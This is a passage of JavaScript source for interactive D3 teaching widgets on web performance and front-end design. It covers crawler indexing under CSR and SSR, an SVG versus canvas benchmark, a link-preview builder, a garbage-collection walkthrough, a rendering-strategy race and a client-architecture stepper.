      R.transition().duration(d).attr('opacity',1).attr('transform',o=>`translate(${rx},${rowY(o.i)-17})`);
      svg.selectAll('path.cn').data(vis,o=>mode+o.i).join(en=>en.append('path').attr('class','cn').attr('fill','none').attr('stroke','var(--c2)').attr('stroke-width',1.5).attr('opacity',0),up=>up,ex=>ex.remove())
        .attr('d',o=>{const y=rowY(o.i)-4,x1=lx+o.r[1]*18+Math.min(rx-lx-30-o.r[1]*18,o.r[0].length*(fs*0.62)+16)+4;return `M${x1},${y}C${(x1+rx)/2},${y} ${(x1+rx)/2},${y} ${rx-4},${y}`;}).transition().duration(d).attr('opacity',.8);
    }});};
  build();
};

VIZ.crawler=el=>{
  const b=hd(el,'Animated: how a page gets indexed','Follow a URL through Google’s pipeline. Switch between client-side rendering and server-side rendering to compare what gets indexed, and when.');
  const ST=['URL found','Crawl: fetch HTML','Index wave 1','Render queue','Headless Chrome','Index wave 2','In search results'];
  let mode='csr';const host=document.createElement('div');
  segs(b,'Rendering',[['csr','Client-side (CSR)'],['ssr','Server-side (SSR/SSG)']],mode,v=>{mode=v;build();});b.appendChild(host);
  const CAP={csr:['Googlebot finds the URL through a link or the sitemap and adds it to the crawl queue.','It fetches the HTML. With CSR, that’s an almost empty shell: <span class="mono">&lt;div id="root"&gt;&lt;/div&gt;</span> plus script tags.','Wave 1 indexes the HTML as fetched: just the title and maybe a meta description. <b>No product content yet.</b>','The page waits in the render queue for spare rendering capacity. This can take seconds or much longer.','Evergreen headless Chromium runs your JS bundle and API calls, and produces the rendered DOM. Slow APIs or errors mean missing content.','Wave 2 indexes the rendered content. Only now are your products searchable on Google. Bing, social bots and most AI crawlers <b>never</b> reach this step.','The page appears in results, later and less reliably than an SSR page would.'],
    ssr:['Googlebot finds the URL through a link or the sitemap.','It fetches the HTML, and with SSR or SSG the HTML already contains the full content, links and meta tags.','Wave 1 indexes everything straight away. Every crawler that fetches HTML sees the same content.','Rendering still happens (for layout and lazy content), but nothing critical depends on it.','Headless Chrome confirms the page; hydration JS isn’t needed for indexing.','Wave 2 adds little. The content was already indexed.','In results quickly, and consistently across search engines and link-preview bots.']};
  const IDX={csr:['','','title only','title only','title only','full content','full content'],ssr:['','','full content','full content','full content','full content','full content']};
  const build=()=>{host.innerHTML='';
    stepPlayer(host,{h:330,states:ST.map((s,i)=>({i,cap:CAP[mode][i],t:i===3&&mode==='csr'?3200:2000})),render:(svg,s,d,W)=>{
      const cols=W>=720?4:W>=440?3:2,bw=Math.min(170,(W-30-(cols-1)*18)/cols),bh=52,gx=18,gy=34;
      const pos=i=>{const r=Math.floor(i/cols),c0=i%cols,c=r%2?cols-1-c0:c0;return{x:15+c*(bw+gx),y:20+r*(bh+gy)};};
      const rows=Math.ceil(ST.length/cols),boxBottom=20+rows*(bh+gy)-gy;
      svg.attr('height',boxBottom+90);d3.select(svg.node().parentNode).style('height',(boxBottom+90)+'px');
      const pts=ST.map((x,i)=>{const p=pos(i);return[p.x+bw/2,p.y+bh/2];});
      svg.selectAll('path.rt').data([0]).join('path').attr('class','rt').attr('fill','none').attr('stroke','var(--line)').attr('stroke-width',3).attr('d',d3.line()(pts));
      const done=pts.slice(0,s.i+1);
      svg.selectAll('path.rd').data([0]).join('path').attr('class','rd').attr('fill','none').attr('stroke','var(--c2)').attr('stroke-width',3).transition().duration(d).attr('d',done.length>1?d3.line()(done):'M0,0');
      const g=svg.selectAll('g.st').data(ST).join(en=>{const e=en.append('g').attr('class','st');e.append('rect').attr('rx',10);e.append('text').attr('text-anchor','middle').attr('font-size',13).attr('font-weight',600);e.append('text').attr('class','sub').attr('text-anchor','middle').attr('font-size',11.5);return e;});
      g.attr('transform',(x,i)=>{const p=pos(i);return`translate(${p.x},${p.y})`;});
      g.select('rect').attr('width',bw).attr('height',bh).transition().duration(d).attr('fill',(x,i)=>i===s.i?'var(--band)':i<s.i?'color-mix(in srgb, var(--c2) 16%, var(--panel))':'var(--panel)').attr('stroke',(x,i)=>i===3&&mode==='csr'?'var(--c4)':'var(--line)');
      g.select('text').attr('x',bw/2).attr('y',22).text(x=>x).attr('fill',(x,i)=>i===s.i?'#fff':'var(--ink)').attr('font-size',bw<130?11.5:13);
      g.select('text.sub').attr('x',bw/2).attr('y',40).text((x,i)=>i===3?(mode==='csr'?'wait: s → days':'not critical'):i===2||i===5?'indexed: '+IDX[mode][i]:'').attr('fill',(x,i)=>i===s.i?'#c8d2ef':'var(--mute)');
      svg.selectAll('circle.tk').data([0]).join('circle').attr('class','tk').attr('r',9).attr('fill','var(--c3)').attr('stroke','#fff').attr('stroke-width',2).transition().duration(d).attr('cx',pts[s.i][0]).attr('cy',pos(s.i).y-2);
      const ix=IDX[mode][s.i]||'nothing yet';
      svg.selectAll('g.ix').data([0]).join(en=>{const e=en.append('g').attr('class','ix');e.append('rect').attr('rx',10).attr('height',46);e.append('text').attr('x',14).attr('y',19).attr('font-size',12.5).attr('fill','var(--mute)').text('What Google can show for this page');e.append('text').attr('class','v').attr('x',14).attr('y',37).attr('font-size',14).attr('font-weight',700);return e;})
        .attr('transform',`translate(15,${boxBottom+24})`).call(e=>{e.select('rect').attr('width',W-30).attr('fill','var(--panel)').attr('stroke','var(--line)');e.select('text.v').text(ix==='title only'?'Only the <title>: product names, prices and text are missing':ix==='full content'?'Full content: titles, text, links, structured data':'Nothing indexed yet').attr('fill',ix==='full content'?'var(--ok)':ix==='title only'?'var(--bad)':'var(--ink)');});
    }});};
  build();
};

VIZ.svgcanvas=el=>{
  const b=hd(el,'Race: SVG (D3) vs canvas','Pick a number of points, then render and animate with each technique. The timings and frame rates are measured live on your device.');
  if(!HAS_D3())return noD3(b);
  let n=5000;
  b.insertAdjacentHTML('beforeend',`<label class="lbl">Points: <b class="sc-n">5,000</b><input type="range" class="sc-r" min="500" max="40000" step="500" value="5000"></label>
  <div class="ctrls"><button class="btn pri" data-a="race">Run the race</button><span class="lbl">Each side draws, then animates for 2 seconds.</span></div>
  <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,300px),1fr));gap:12px"><div><p class="lbl" style="margin:0 0 4px"><b>SVG</b> · one DOM node per point</p><div class="anim sc-s" style="height:220px"><svg width="100%" height="220"></svg></div><div class="metric sc-ms"></div></div><div><p class="lbl" style="margin:0 0 4px"><b>Canvas</b> · one bitmap</p><div class="anim sc-c" style="height:220px"><canvas style="width:100%;height:220px;display:block"></canvas></div><div class="metric sc-mc"></div></div></div><div class="step-note sc-note">Press "Run the race". With 20,000+ points, SVG usually drops to a few frames per second while canvas stays smooth.</div>`);
  const svgEl=b.querySelector('.sc-s svg'),cv=b.querySelector('canvas'),ctx=cv.getContext('2d');
  b.querySelector('.sc-r').oninput=e=>{n=+e.target.value;b.querySelector('.sc-n').textContent=n.toLocaleString('en-IN');};
  const pts=()=>d3.range(n).map(()=>[Math.random(),Math.random()]);
  const anim=(step,done)=>{let f=0;const t0=performance.now();const loop=()=>{step(f++);if(performance.now()-t0<2000)requestAnimationFrame(loop);else done(f/((performance.now()-t0)/1000));};requestAnimationFrame(loop);};
  const met=(box,ms,fps)=>{box.innerHTML=`<div><span>First render</span><b>${ms.toFixed(0)} ms</b></div><div><span>Animation</span><b style="color:${fps<30?'var(--bad)':'var(--ok)'}">${fps==null?'…':fps.toFixed(0)+' fps'}</b></div>`;};
  b.querySelector('[data-a=race]').onclick=async()=>{const P=pts(),W=svgEl.clientWidth,H=220;const btn=b.querySelector('[data-a=race]');btn.disabled=true;
    b.querySelector('.sc-note').textContent='Running SVG…';
    const sel=d3.select(svgEl);sel.selectAll('*').remove();
    let t=performance.now();const cs=sel.selectAll('circle').data(P).join('circle').attr('r',1.6).attr('fill','#3b4fd8').attr('cx',p=>p[0]*W).attr('cy',p=>p[1]*H);svgEl.getBoundingClientRect();const sms=performance.now()-t;met(b.querySelector('.sc-ms'),sms,null);
    await new Promise(r=>setTimeout(r,60));
    anim(f=>{cs.attr('cx',p=>(p[0]*W+Math.sin(f/10+p[1]*6)*6)).attr('cy',p=>p[1]*H+Math.cos(f/10+p[0]*6)*6);},fps=>{met(b.querySelector('.sc-ms'),sms,fps);sel.selectAll('*').remove();
      b.querySelector('.sc-note').textContent='Running canvas…';const dpr=window.devicePixelRatio||1,CW=cv.clientWidth;cv.width=CW*dpr;cv.height=H*dpr;ctx.setTransform(dpr,0,0,dpr,0,0);
      const paint=f=>{ctx.clearRect(0,0,CW,H);ctx.fillStyle='#14a3a3';ctx.beginPath();for(const p of P){const x=p[0]*CW+Math.sin(f/10+p[1]*6)*6,y=p[1]*H+Math.cos(f/10+p[0]*6)*6;ctx.moveTo(x+1.6,y);ctx.arc(x,y,1.6,0,6.283);}ctx.fill();};
      const t2=performance.now();paint(0);const cms=performance.now()-t2;met(b.querySelector('.sc-mc'),cms,null);
      anim(paint,fps2=>{met(b.querySelector('.sc-mc'),cms,fps2);btn.disabled=false;b.querySelector('.sc-note').textContent=`SVG: ${fps.toFixed(0)} fps, canvas: ${fps2.toFixed(0)} fps with ${n.toLocaleString('en-IN')} points. SVG pays for style, layout and paint of every node; canvas just repaints pixels.`;});});
  };
};

VIZ.ogpreview=el=>{
  const b=hd(el,'Link preview builder','Edit the head tags and see how Google and a chat app would render your link. Character counters warn when text will be truncated.');
  const v={t:'Running shoes for flat feet · Stride',d:'Lightweight, cushioned running shoes designed for overpronation. Free delivery across India and 30-day returns.',u:'https://stride.in/shoes/flat-feet',s:'Stride',c:'#0b7c88'};
  b.insertAdjacentHTML('beforeend',`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,300px),1fr));gap:16px"><div class="og-f" style="display:grid;gap:8px">
  <label class="lbl">&lt;title&gt; <span class="og-tc"></span><input type="text" data-k="t"></label>
  <label class="lbl">meta description <span class="og-dc"></span><textarea data-k="d" rows="3" style="width:100%;font:15px inherit;padding:9px 12px;border:1px solid var(--line);border-radius:9px;background:var(--bg);color:var(--ink)"></textarea></label>
  <label class="lbl">canonical / og:url<input type="text" data-k="u"></label>
  <label class="lbl">og:site_name<input type="text" data-k="s"></label>
  <div class="ctrls"><span class="lbl">og:image colour</span>${['#0b7c88','#e0115f','#3b4fd8','#e8a200'].map(c=>`<button class="btn" data-c="${c}" style="width:40px;background:${c}" aria-label="Image colour ${c}"></button>`).join('')}</div></div>
  <div><p class="lbl" style="margin:0 0 6px">Google result</p><div class="og-g" style="background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:14px 16px;font-family:arial,sans-serif"></div>
  <p class="lbl" style="margin:14px 0 6px">Chat link card</p><div class="og-w" style="background:var(--soft);border-radius:12px;overflow:hidden;max-width:360px;border:1px solid var(--line)"></div></div></div><pre class="og-code"><code></code></pre>`);
  b.querySelectorAll('[data-k]').forEach(i=>i.value=v[i.dataset.k]);
  const host=u=>{try{return new URL(u).host}catch(e){return u}};
  const cut=(s,n)=>s.length>n?s.slice(0,n-1).trimEnd()+'…':s;
  const draw=()=>{const tl=v.t.length,dl=v.d.length;
    b.querySelector('.og-tc').innerHTML=`<b style="color:${tl>60?'var(--bad)':'var(--ok)'}">${tl}/60</b>`;b.querySelector('.og-dc').innerHTML=`<b style="color:${dl>155?'var(--bad)':dl<70?'var(--acc2)':'var(--ok)'}">${dl}/155</b>`;
    let path='';try{path=new URL(v.u).pathname.split('/').filter(Boolean).join(' › ')}catch(e){}
    b.querySelector('.og-g').innerHTML=`<div style="font-size:13px;color:var(--mute)">${esc(v.s)} <span style="opacity:.8">${esc(host(v.u))}${path?' › '+esc(path):''}</span></div><div style="font-size:19px;color:#4b6bfb;margin:4px 0;line-height:1.3">${esc(cut(v.t,60))}</div><div style="font-size:14px;color:var(--mute);line-height:1.5">${esc(cut(v.d,155))}</div>`;
    b.querySelector('.og-w').innerHTML=`<div style="height:150px;background:${v.c};display:grid;place-items:center;color:#fff;font:800 22px Inter">${esc(v.s)}</div><div style="padding:10px 12px"><div style="font-size:12.5px;color:var(--mute)">${esc(host(v.u))}</div><div style="font-weight:700;font-size:15px;margin:2px 0">${esc(cut(v.t,70))}</div><div style="font-size:13.5px;color:var(--mute)">${esc(cut(v.d,90))}</div></div>`;
    b.querySelector('.og-code code').textContent=`<title>${v.t}</title>\n<meta name="description" content="${v.d}">\n<link rel="canonical" href="${v.u}">\n<meta property="og:type" content="website">\n<meta property="og:site_name" content="${v.s}">\n<meta property="og:title" content="${v.t}">\n<meta property="og:description" content="${v.d}">\n<meta property="og:url" content="${v.u}">\n<meta property="og:image" content="${v.u.replace(/\/[^/]*$/,'')}/og.png">  <!-- 1200×630, absolute URL -->\n<meta name="twitter:card" content="summary_large_image">`;};
  b.addEventListener('input',e=>{const k=e.target.dataset.k;if(k){v[k]=e.target.value;draw();}});
  b.addEventListener('click',e=>{const t=e.target.closest('[data-c]');if(t){v.c=t.dataset.c;draw();}});
  draw();
};
VIZ.gcanim=el=>{
  const b=hd(el,'Animated: mark-and-sweep garbage collection','Step through one GC cycle: mark everything reachable from the roots, then sweep the rest. The last steps show a classic leak.');
  const N={win:['window','root',0.08,0.22],stk:['call stack','root',0.08,0.62],A:['appState','obj',0.4,0.15],B:['user','obj',0.4,0.5],C:['cart','obj',0.72,0.32],D:['oldModal','obj',0.48,0.86],E:['onClose','obj',0.78,0.86],G:['resize listener','obj',0.4,0.15],F:['detached <div>','obj',0.72,0.15]};
  const E0=[['win','A'],['stk','B'],['A','C'],['B','C'],['D','E'],['E','D']];
  const S=[
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:[],dead:[],cap:'The heap holds objects linked by references. <b>Roots</b> are always reachable: globals (window) and the call stack. oldModal and onClose reference each other, but nothing else references them.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk'],dead:[],cap:'<b>Mark phase</b> starts at the roots.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk','A','B'],dead:[],cap:'Follow every reference from the roots: appState and user are reachable, so they’re marked live.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk','A','B','C'],dead:[],cap:'cart is reachable through both. Marking is a graph traversal, so each object is visited once.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk','A','B','C'],dead:['D','E'],cap:'Marking is done. oldModal and onClose were <b>never reached</b>. They reference each other, but a cycle doesn’t keep anything alive; only reachability from a root does.'},
    {nodes:['win','stk','A','B','C'],edges:E0.slice(0,4),mark:['win','stk','A','B','C'],dead:[],cap:'<b>Sweep phase</b>: unmarked objects are freed. Real engines also compact memory and do much of this work incrementally and concurrently to avoid long pauses.'},
    {nodes:['win','stk','B','C','G','F'],edges:[['stk','B'],['B','C'],['win','G'],['G','F']],mark:['win','stk','B','C','G','F'],dead:[],cap:'<b>A leak:</b> a component added a resize listener on window and was unmounted without removing it. The listener’s closure references the component’s DOM node, so the <b>detached &lt;div&gt;</b> stays reachable from window and is never collected.'},
    {nodes:['win','stk','B','C','G','F'],edges:[['stk','B'],['B','C'],['G','F']],mark:['win','stk','B','C'],dead:['G','F'],cap:'<b>The fix:</b> removeEventListener (or abort its AbortController signal) in the effect cleanup. With the window reference gone, the listener and the detached node become unreachable and the next GC frees them.'}];
  stepPlayer(b,{h:330,states:S,render:(svg,s,d,W)=>{
    const H=330,px=n=>Math.max(70,Math.min(W-70,N[n][2]*W)),py=n=>24+N[n][3]*(H-60),nw=n=>Math.min(W*0.26,N[n][0].length*7.4+26);
    const st=n=>s.dead.includes(n)?'dead':s.mark.includes(n)?'live':'idle';
    const col={idle:'var(--line2)',live:'var(--c2)',dead:'var(--bad)'};
    svg.selectAll('path.e').data(s.edges,e=>e.join('>')).join(en=>en.append('path').attr('class','e').attr('fill','none').attr('stroke-width',2).attr('opacity',0),up=>up,ex=>ex.transition().duration(d).attr('opacity',0).remove())
      .transition().duration(d).attr('opacity',1).attr('stroke',e=>s.mark.includes(e[0])&&s.mark.includes(e[1])?'var(--c2)':'var(--line2)')
      .attr('d',e=>{const x1=px(e[0]),y1=py(e[0]),x2=px(e[1]),y2=py(e[1]);const bend=(e[0]==='E'||e[0]==='D')?(e[0]==='D'?-22:22):0;return `M${x1},${y1+bend*0}Q${(x1+x2)/2},${(y1+y2)/2+bend} ${x2},${y2}`;});
    const g=svg.selectAll('g.n').data(s.nodes,k=>k).join(en=>{const e=en.append('g').attr('class','n').attr('opacity',0).attr('transform',k=>`translate(${px(k)},${py(k)})`);e.append('rect').attr('rx',8).attr('height',34).attr('y',-17);e.append('text').attr('text-anchor','middle').attr('y',5).attr('font-size',13).style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.transition().duration(d).attr('opacity',0).attr('transform',k=>`translate(${px(k)},${py(k)}) scale(.6)`).remove());
    g.raise();
    g.select('rect').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('fill',k=>N[k][1]==='root'?'var(--band)':st(k)==='live'?'color-mix(in srgb, var(--c2) 18%, var(--panel))':st(k)==='dead'?'color-mix(in srgb, var(--bad) 14%, var(--panel))':'var(--panel)').attr('stroke',k=>N[k][1]==='root'?'var(--band)':col[st(k)]).attr('stroke-width',k=>st(k)==='idle'?1:2);
    g.select('text').text(k=>N[k][0]).attr('fill',k=>N[k][1]==='root'?'#fff':'var(--ink)');
    g.transition().duration(d).attr('opacity',1).attr('transform',k=>`translate(${px(k)},${py(k)})`);
  }});
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--band);background:var(--band)"></i>Root</span><span><i style="border-color:var(--c2)"></i>Marked reachable</span><span><i style="border-color:var(--bad)"></i>Unreachable, will be freed</span>';b.appendChild(lg);
};
VIZ.renderrace=el=>{
  const b=hd(el,'Animated: rendering strategies race','Press Play to load the same product page five ways over about 2 seconds on a mid-range phone. Watch when content first appears (●) and when the page becomes interactive (◆).');
  const R=[
    {n:'CSR (SPA)',s:[['n',0,8],['j',8,45],['n',45,70],['j',70,78]],c:78,i:78,note:'empty shell, then JS, then data'},
    {n:'SSR',s:[['s',0,40],['n',40,48],['j',48,80]],c:48,i:80,note:'server renders with data, then hydrates'},
    {n:'SSG / ISR',s:[['n',0,8],['j',8,40]],c:8,i:40,note:'prebuilt HTML from the CDN'},
    {n:'Streaming SSR',s:[['s',0,6],['n',6,10],['s',10,42],['j',10,45]],c:10,i:45,note:'shell first, slow parts streamed in'},
    {n:'PPR',s:[['n',0,8],['s',8,38],['j',8,36]],c:8,i:36,note:'static shell from CDN, dynamic holes streamed'}];
  const C={s:'var(--c1)',n:'var(--c2)',j:'var(--c3)'};
  timePlayer(b,{h:330,duration:7000,ms:2000,draw:(svg,t,W)=>{
    const T=t*100,x0=W<560?96:130,x1=W-16,sx=v=>x0+(x1-x0)*v/100,rh=50,y0=26;
    svg.selectAll('text.rl').data(R).join('text').attr('class','rl').attr('x',10).attr('y',(r,i)=>y0+i*rh+19).attr('font-size',W<560?11.5:13).attr('font-weight',600).attr('fill','var(--ink)').text(r=>r.n);
    svg.selectAll('text.rn').data([]).join('text').attr('class','rn').attr('x',10).attr('y',(r,i)=>y0+i*rh+35).attr('font-size',11).attr('fill','var(--mute)').text(r=>r.note.length>20?r.note.slice(0,19)+'…':r.note);
    svg.selectAll('rect.tr').data(R).join('rect').attr('class','tr').attr('x',x0).attr('y',(r,i)=>y0+i*rh+4).attr('width',x1-x0).attr('height',24).attr('rx',5).attr('fill','var(--soft)');
    const segs=R.flatMap((r,i)=>r.s.map((s,j)=>({k:i+'-'+j,i,c:C[s[0]],a:s[1],z:s[2],lane:r.s.filter(q=>q[1]<s[2]&&q[2]>s[1]).length>1?(s[0]==='j'?1:0):-1})));
    svg.selectAll('rect.sg').data(segs,s=>s.k).join('rect').attr('class','sg').attr('rx',4).attr('fill',s=>s.c)
      .attr('y',s=>y0+s.i*rh+4+(s.lane===1?12:0)).attr('height',s=>s.lane>=0?12:24)
      .attr('x',s=>sx(s.a)).attr('width',s=>Math.max(0,sx(Math.min(T,s.z))-sx(s.a)));
    const mk=R.flatMap((r,i)=>[{k:'c'+i,i,v:r.c,sh:'c'},{k:'i'+i,i,v:r.i,sh:'i'}]);
    svg.selectAll('path.mk').data(mk,m=>m.k).join('path').attr('class','mk')
      .attr('d',m=>m.sh==='c'?d3.symbol(d3.symbolCircle,90)():d3.symbol(d3.symbolDiamond,110)())
      .attr('transform',m=>`translate(${sx(m.v)},${y0+m.i*rh+16})`).attr('fill',m=>m.sh==='c'?'var(--ok)':'var(--acc)').attr('stroke','var(--panel)').attr('stroke-width',1.5)
      .attr('opacity',m=>T>=m.v?1:0);
    svg.selectAll('line.ph').data([0]).join('line').attr('class','ph').attr('stroke','var(--ink)').attr('stroke-width',1.5).attr('x1',sx(T)).attr('x2',sx(T)).attr('y1',16).attr('y2',y0+R.length*rh);
    const ax=[0,25,50,75,100];
    svg.selectAll('text.ax').data(ax).join('text').attr('class','ax').attr('x',v=>sx(v)).attr('y',y0+R.length*rh+16).attr('text-anchor',(v,i)=>i===0?'start':i===4?'end':'middle').attr('font-size',11).attr('fill','var(--mute)').text(v=>v*20+' ms');
    const L=[['Server work','var(--c1)'],['Network','var(--c2)'],['JS download, run, hydrate','var(--c3)']];
    svg.selectAll('g.lg').data(L).join(en=>{const g=en.append('g').attr('class','lg');g.append('rect').attr('width',12).attr('height',12).attr('rx',3);g.append('text').attr('x',17).attr('y',10.5).attr('font-size',11.5).attr('fill','var(--mute)');return g;})
      .attr('transform',(l,i)=>`translate(${x0+i*(W<560?(W-x0)/3:Math.min(170,(W-x0-165)/2))},2)`).call(g=>{g.select('rect').attr('fill',l=>l[1]);g.select('text').text(l=>W<560?l[0].split(' ')[0]:l[0]);});
  },caption:t=>{const T=t*100;
    if(T<9)return '<b>0–180 ms.</b> The CDN answers SSG and PPR almost instantly with prebuilt HTML. CSR also gets HTML quickly, but it’s an empty shell. SSR is still rendering on the server.';
    if(T<45)return '<b>Content is visible</b> for SSG, PPR and the streaming shell. SSR shows content at ~960 ms, once the server has fetched data and rendered. CSR is still downloading JavaScript, with a blank or spinner screen.';
    if(T<79)return '<b>Hydration.</b> SSG, PPR and streaming pages are already interactive. SSR content is visible but not yet interactive while its JS hydrates: clicks in this gap feel broken. CSR is now fetching data from the browser.';
    if(T<99.5)return '<b>CSR finally renders</b> at ~1.56 s, after JS and a client-side data request. Its first content and interactivity arrive together, but late.';
    return '<b>Summary.</b> Static and PPR win first paint; streaming hides slow data behind a fast shell; SSR is fresh but waits for the server; CSR waits for JS and then data. Real numbers depend on data latency and bundle size: measure your own pages.';}});
};

VIZ.radio=el=>{
  const b=hd(el,'Stepper: the RADIO framework in a 45-minute round','Step through how to spend the interview, using "design a news feed" as the running example.');
  const P=[['R','Requirements',5],['A','Architecture',7],['D','Data model',5],['I','Interface',7],['O','Optimisations',20]];
  const S=[
    {k:-1,cap:'Five steps, roughly in this order. The bar widths show a typical time split in a 45-minute round: the deep dives at the end are where seniority shows, so keep the first four brisk.'},
    {k:0,cap:'<b>Requirements (~5 min).</b> Ask what changes the design: content types (text, images, video), interactions (like, comment, post), live updates, devices and networks, SEO, a11y and languages. Write functional, non-functional and out-of-scope lists.'},
    {k:1,cap:'<b>Architecture (~7 min).</b> Draw boxes: SSR the first page, a virtualised FeedList of PostCards, a Composer, a query cache for server state, an API client, an SSE connection for new posts, a CDN for media.'},
    {k:2,cap:'<b>Data model (~5 min).</b> Post, User, Media and a FeedPage of post ids with a nextCursor. Normalise posts and users so a like updates everywhere. Decide what’s in the URL, the cache and local state.'},
    {k:3,cap:'<b>Interface (~7 min).</b> GET /feed?cursor&limit, POST and DELETE /posts/:id/like, POST /posts with an idempotency key, an SSE stream for new posts. Component props: PostCard({ post, onLike }).'},
    {k:4,cap:'<b>Optimisations (~20 min).</b> Pick the deep dives that matter: infinite scroll with IntersectionObserver, virtualisation, image strategy, optimistic likes with rollback, new-posts banner, a11y (role="feed"), offline cache, error states, performance budgets.'},
    {k:5,cap:'<b>Wrap up (last minute).</b> Summarise the design, name the trade-offs you made and what you’d do with more time (monitoring, testing strategy, rollout behind a flag).'}];
  stepPlayer(b,{h:200,states:S,render:(svg,s,d,W)=>{
    const tot=P.reduce((a,p)=>a+p[2],0),x0=10,w=W-20;let acc=0;
    const D=P.map((p,i)=>{const o={i,l:p[0],n:p[1],m:p[2],x:x0+w*acc/tot,w:w*p[2]/tot};acc+=p[2];return o;});
    const g=svg.selectAll('g.st').data(D).join(en=>{const e=en.append('g').attr('class','st');e.append('rect').attr('rx',8).attr('y',40).attr('height',90);e.append('text').attr('class','big').attr('y',88).attr('text-anchor','middle').attr('font-size',30).attr('font-weight',800);e.append('text').attr('class','nm').attr('y',114).attr('text-anchor','middle').attr('font-size',12);e.append('text').attr('class','mn').attr('y',156).attr('text-anchor','middle').attr('font-size',12);return e;});
    const on=x=>s.k===x.i||s.k===5;
    g.select('rect').attr('x',x=>x.x+2).attr('width',x=>Math.max(0,x.w-4)).transition().duration(d)
      .attr('fill',x=>on(x)?'color-mix(in srgb, var(--mc, var(--acc)) 22%, var(--panel))':s.k<0?'var(--panel)':x.i<s.k?'var(--soft)':'var(--panel)')
      .attr('stroke',x=>on(x)?'var(--mc, var(--acc))':'var(--line)').attr('stroke-width',x=>on(x)?2.5:1);
    g.select('text.big').attr('x',x=>x.x+x.w/2).text(x=>x.l).attr('fill',x=>on(x)?'var(--ink)':'var(--mute)');
    g.select('text.nm').attr('x',x=>x.x+x.w/2).text(x=>x.n.length*6.8+10<x.w?x.n:x.w>50?x.n.slice(0,Math.max(3,Math.floor(x.w/7.5)-1))+'…':'').attr('fill','var(--mute)');
    g.select('text.mn').attr('x',x=>x.x+x.w/2).text(x=>'~'+x.m+' min').attr('fill',x=>on(x)?'var(--ink)':'var(--mute)');
    svg.selectAll('text.ttl').data([0]).join('text').attr('class','ttl').attr('x',10).attr('y',24).attr('font-size',13).attr('fill','var(--mute)').text(s.k<0?'A 45-minute round':s.k===5?'All five steps, then summarise':'Now: '+P[s.k][1]);
  }});
};

VIZ.clientarch=el=>{
  const b=hd(el,'Stepper: how a modern client architecture handles a request','Follow data through the layers of a typical React or Next.js app: first load, a user action, a real-time update, and the platform services watching it all.');
  const N={
    cdn:['CDN','delivery',0.1,0.15],srv:['Server / RSC','delivery',0.1,0.55],
    view:['View: pages, features, design system','view',0.5,0.08],
    sc:['Server-state cache','state',0.3,0.36],url:['URL state','state',0.5,0.36],ui:['UI / global store','state',0.7,0.36],
    api:['API client','data',0.4,0.66],rt:['Real-time (SSE / WS)','data',0.66,0.66],
    be:['Backend / BFF','ext',0.5,0.92],obs:['Monitoring and flags','plat',0.89,0.15]};
  const S=[
    {on:Object.keys(N),e:[],cap:'The layers: delivery (CDN, server rendering), the view, state split by kind, a single API client and a real-time channel, the backend or BFF, and platform services. Each box has one responsibility.'},
    {on:['cdn','srv','be','view'],e:[['cdn','srv'],['srv','be'],['srv','view']],cap:'<b>First load.</b> The CDN serves static assets and cached HTML; for dynamic routes the server (SSR or Server Components) fetches from the backend and sends HTML, so content shows before client JS runs.'},
    {on:['view','sc','url'],e:[['srv','sc'],['sc','view'],['url','view']],cap:'<b>Hydration.</b> Data fetched on the server seeds the client cache, so the client doesn’t refetch it. Filters and tabs are read from the URL. The view becomes interactive.'},
    {on:['view','ui','sc','api','be'],e:[['view','ui'],['view','sc'],['sc','api'],['api','be']],cap:'<b>A user likes a post.</b> The view updates the server-state cache optimistically and calls a mutation; the API client adds auth, retries and error normalisation before calling the backend.'},
    {on:['be','api','sc','view'],e:[['be','api'],['api','sc'],['sc','view']],cap:'<b>The response</b> reconciles the cache (or rolls back on failure), and every component reading that post re-renders from the same normalised entry.'},
    {on:['be','rt','sc','view'],e:[['be','rt'],['rt','sc'],['sc','view']],cap:'<b>A real-time event</b> (new comment) arrives over SSE or a WebSocket. The connection manager writes it into the same cache instead of keeping a separate copy, so there’s one source of truth.'},
    {on:['obs','view','api'],e:[['view','obs'],['api','obs']],cap:'<b>Platform services</b> watch everything: errors and Web Vitals from the view, API failures and latency from the client, and feature flags that decide what the view renders.'}];
  const col={delivery:'var(--c2)',view:'var(--c1)',state:'var(--c3)',data:'var(--c4)',ext:'var(--mute)',plat:'var(--acc)'};
  stepPlayer(b,{h:360,states:S,render:(svg,s,d,W)=>{
    const H=360,narrow=W<560,px=k=>Math.max(nw(k)/2+6,Math.min(W-nw(k)/2-6,N[k][2]*W)),py=k=>22+N[k][3]*(H-50),nw=k=>Math.min(narrow?W*0.3:(k==='view'?W*0.4:W*0.22),N[k][0].length*6.6+20),lab=k=>{const t=N[k][0];const mx=Math.floor((nw(k)-12)/6.4);return t.length>mx?t.slice(0,mx-1)+'…':t;};
    const ed=svg.selectAll('line.e').data(s.e,e=>e.join('>')).join(en=>en.append('line').attr('class','e').attr('stroke','var(--acc)').attr('stroke-width',2.5).attr('marker-end','url(#caarr)').attr('opacity',0),up=>up,ex=>ex.remove());
    if(svg.select('defs').empty()){svg.append('defs').append('marker').attr('id','caarr').attr('viewBox','0 0 10 10').attr('refX',9).attr('refY',5).attr('markerWidth',7).attr('markerHeight',7).attr('orient','auto').append('path').attr('d','M0,0L10,5L0,10z').attr('fill','var(--acc)');}
    ed.each(function(e){const a=e[0],z=e[1],x1=px(a),y1=py(a),x2=px(z),y2=py(z),L=Math.hypot(x2-x1,y2-y1)||1,ux=(x2-x1)/L,uy=(y2-y1)/L,sh=20;d3.select(this).attr('x1',x1+ux*sh).attr('y1',y1+uy*sh).attr('x2',x2-ux*sh).attr('y2',y2-uy*sh);}).transition().duration(d).attr('opacity',1);
